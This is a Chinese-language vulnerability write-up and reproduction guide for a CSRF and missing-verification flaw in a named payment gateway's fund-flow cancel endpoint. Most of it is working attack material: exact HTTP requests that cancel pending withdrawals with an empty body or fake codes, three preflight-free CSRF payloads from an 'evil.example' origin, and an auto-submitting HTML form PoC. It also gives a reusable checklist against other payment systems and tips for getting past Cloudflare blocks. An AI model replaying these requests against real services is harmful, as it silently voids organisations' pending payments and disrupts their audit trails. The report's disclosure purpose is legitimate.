# INFINI gateway 资金单据 cancel：缺邮箱二次验证 + 免预检 CSRF

## 一句话

`POST /organization/user/fund-flow-entries/{entry_id}/cancel` 是资金单据（quick-transfer 提现）的销毁写面：
① 完全不需要邮箱验证码（空 body `{}` 即成功，假码也成功）；
② 不校验 Origin/Referer、不校验 Content-Type（`text/plain`、`Origin: null`、`form-urlencoded` 三种浏览器免预检形态均落库）。
后果是受害者本组织的 `pending_approval` / `ready_to_pay` 资金单被静默 `cancelled`（资金流程 DoS），无资金流动。

- 类别：CSRF / 业务逻辑（写面缺二次验证 + 缺 Origin/Content-Type 校验）
- 定级：medium（资金单据销毁、业务破坏；租户归属校验有效，未放大到跨组织/盗资金）

## 前置条件

- 目标组织任一已登录会话：`Cookie: access_token=<JWT>`（Cookie `Domain=infini.money`）。
- 组织内存在一张 `status=pending_approval` 或 `ready_to_pay` 的 quick-transfer / withdraw 单，且已知其 `entry_id`（格式 `ffe_<32hex>`）。
- 出口能过 Cloudflare（实测经 `http://127.0.0.1:17890`，带完整 Chrome 头；注意别让全局 `HTTP_PROXY` 干扰）。
- 复现会真实改状态：每验证一种形态请**重新造一张单**，不要复用同一张。

## 第 1 步：造一张待执行资金单

```bash
POST https://gateway.infini.money/organization/quick-transfer/requests
Cookie: access_token=<AT>
Content-Type: application/json

{"transfer_method":"on_chain",
 "target_amount":"0.01",
 "note":"kb-demo",
 "on_chain":{"chain_id":"TRON","token_id":"TRON_USDT",
             "wallet_address":"<合法 TRON 地址>"}}
```

期望：

```json
{"code":0,"message":"","data":{"entry_id":"ffe_<32hex>",
  "reference_type":"withdraw","status":"pending_approval","workflow_instance_id":6427}}
```

## 第 2 步：确认处于可取消态

```bash
GET https://gateway.infini.money/organization/user/fund-flow-entries/<entry_id>
Cookie: access_token=<AT>
```

期望 `data.entry.status` 为 `ready_to_pay`（或 `pending_approval`），`approval.status=pending`。

## 第 3 步：无验证码对照 —— 空 body 即销毁

```bash
POST https://gateway.infini.money/organization/user/fund-flow-entries/<entry_id>/cancel
Cookie: access_token=<AT>
Content-Type: application/json

{}
```

实测：

```json
{"code":0,"message":"","data":{"entry":{"status":"cancelled",
  "completed_at":1793854481,"approval":{"instance_id":6427,"status":"cancelled"}}}}
```

回读 `GET .../fund-flow-entries/<entry_id>` → `status=cancelled`。
再取消一次 → `{"code":30013,"message":"fund flow entry cannot be cancelled"}`（状态机确实生效）。

## 第 4 步：CSRF 三形态（各用一张新单）

### a) text/plain + 外域 Origin（JSON 走私，浏览器无预检）

```http
POST /organization/user/fund-flow-entries/<entry_id>/cancel HTTP/1.1
Host: gateway.infini.money
Cookie: access_token=<AT>
Origin: https://evil.example
Content-Type: text/plain;charset=UTF-8

{"entry_id":"<entry_id>","reason":"csrf-tp"}
```

### b) Origin: null（sandboxed iframe / file: 页面）

```http
POST /organization/user/fund-flow-entries/<entry_id>/cancel HTTP/1.1
Cookie: access_token=<AT>
Origin: null
Content-Type: text/plain;charset=UTF-8

{"entry_id":"<entry_id>","reason":"csrf-null"}
```

### c) 纯表单（无 JS、无预检）

```http
POST /organization/user/fund-flow-entries/<entry_id>/cancel HTTP/1.1
Cookie: access_token=<AT>
Origin: https://evil.example
Content-Type: application/x-www-form-urlencoded

entry_id=<entry_id>&reason=csrf-form
```

三种实测均 `HTTP 200 {"code":0,..."status":"cancelled"}` 且 `completed_at` 写入，非仅回显。

浏览器侧最小 PoC（依赖 Cookie 是否随请求携带，见「边界」）：

```html
<form action="https://gateway.infini.money/organization/user/fund-flow-entries/<ENTRY_ID>/cancel" method="POST">
  <input name="entry_id" value="<ENTRY_ID>">
</form>
<script>document.forms[0].submit()</script>
```

纯表单只能传 `entry_id`/`reason`，服务端不要求其它字段 —— 这点本身就是缺陷证据。

## 第 5 步：证明验证码根本没被消费

```bash
POST .../cancel
{"entry_id":"<entry_id>","verify_code":"111111","email_verify_code":"111111"}
```

实测 `200 {"code":0,"status":"cancelled"}` —— handler 不读这些字段，与同族 `execute` 强制 `type=5` 邮箱码形成对照。

## 第 6 步：判据与回读

| 检查 | 期望 |
|---|---|
| cancel 响应 | `HTTP 200 {"code":0}` |
| `GET .../fund-flow-entries/<id>` | `status=cancelled`，`completed_at` 非空，`approval.status=cancelled` |
| `GET /organization/workflow/pending-tasks/my` | 该单对应审批任务消失 |
| `GET /organization/account/daily-withdraw-amount` | 前后不变（`{"amount":"0"}` 等） |
| 余额/DWA | 零变化，无资金流动 |

**阴性对照（必做，防止误报）：**

1. 对已取消单再 cancel → `{"code":30013,"message":"fund flow entry cannot be cancelled"}`。
2. 换另一组织会话取消该 `entry_id` → `HTTP 200 {"code":404,"message":"fund flow entry not found"}`；
   随机 `ffe_<32hex>`、随机增删子路径同 404 ⇒ 归属校验有效，影响限于受害者本组织。

## 边界（定级依据，别过度声称）

- 只能销毁**受害者本组织**的待执行单据；不能跨租户、不能改金额/收款地址、不产生任何入账。
- 登录 Cookie 为 `SameSite=Lax`：跨站表单 POST 默认不带 Cookie（Lax 只对顶层 GET 导航放行）。
  因此浏览器侧需要「同站 JS 载体」（例如同产品收银台结果页 `success_url` 未校验 scheme 造成的**同源 DOM XSS**，
  在 checkout 源内发起请求）或已窃取的会话令牌（若令牌在登出/改密后仍有效，则范围更大）。
- 真正的业务风险：审批中的提现单被静默作废 → 资金流程 DoS / 业务中断 / 审计记录被抹（`approval` 一并置 cancelled）。

## 通用迁移（同类目标照做）

对资金/订单系统的 `cancel` / `revoke` / `void` / `close` / `batch-cancel` 逐一跑「五连」：

1. 空 body `{}`；
2. 伪造验证码（`verify_code` / `email_verify_code` 都塞 `111111`）；
3. `Content-Type: text/plain` + `Origin: https://evil.example`；
4. `Origin: null`；
5. `application/x-www-form-urlencoded`。

判据三件套：**写成功 + 回读状态变化 + 同族正向操作（execute/confirm）强制验证码**。
同族接口之间「验证码要求不一致」本身就是最强的判据 —— 说明校验写在 handler 里而不是公共中间件。

## 失败常见原因

- 用已取消/已完成的单据测 → `30013`，误判为「有防护」（请重新造单）。
- 只打 JSON 形态，没试 `text/plain` / `form-urlencoded` 就断言「不可 CSRF」。
- 只看 HTTP 200 / `code0` 不做回读，可能命中回显假象。
- 跨组织测试 404 就以为端点不存在（其实是归属校验在起作用）。
- 被 Cloudflare 403 拦（敏感路径），属环境阻断，不是证否；换出口并补完整浏览器头重试。
